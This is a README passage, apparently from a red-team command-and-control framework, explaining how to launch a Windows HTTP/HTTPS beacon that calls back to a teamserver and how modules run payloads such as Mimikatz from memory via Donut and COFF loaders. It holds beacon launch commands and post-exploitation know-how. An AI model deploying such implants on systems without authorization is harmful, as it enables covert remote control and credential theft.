# Windows Beacon

Windows Beacons and command modules are compiled separately in another [project](https://github.com/maxDcb/C2Implant), but a compiled version is provided in ./Release/Beacons and ./Release/Modules to be able to use it directly.

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/ReleaseModulesBeacons.png?raw=true)

To launch a beacon available in ./Release/Beacons use the following syntax on a windows machine:  

```
.\BeaconHttp.exe IP_TEAMSERVER PORT_LISTENER http/https
.\BeaconHttp.exe 10.10.52.5 8443 https
.\BeaconHttp.exe 10.10.52.5 80 http
```

When the Beacon is started and connect to the TeamServer, a new session is started from where you can interact with the Beacon:

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/NewSession.png?raw=true)

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/SessionInteract.png?raw=true)

Windows beacon uses primarily windows API and start with no module loaded. Modules are loaded at runtime using "MemoryModule" project to load DLL sent by the TeamServer to the beacon.  

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/loadModule.png?raw=true)

AssemblyExec & Inject, that use Donut project, make it possible to launch binary EXE, DLL, managed or unmanaged direclty from memory on the remote host.

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/AssemblyExecMimikatz.png?raw=true)

Coff, that use COFFLoader project, is used to run Coff files.  

![alt text](https://github.com/maxDcb/C2TeamServer/blob/master/images/coffDir.png?raw=true)
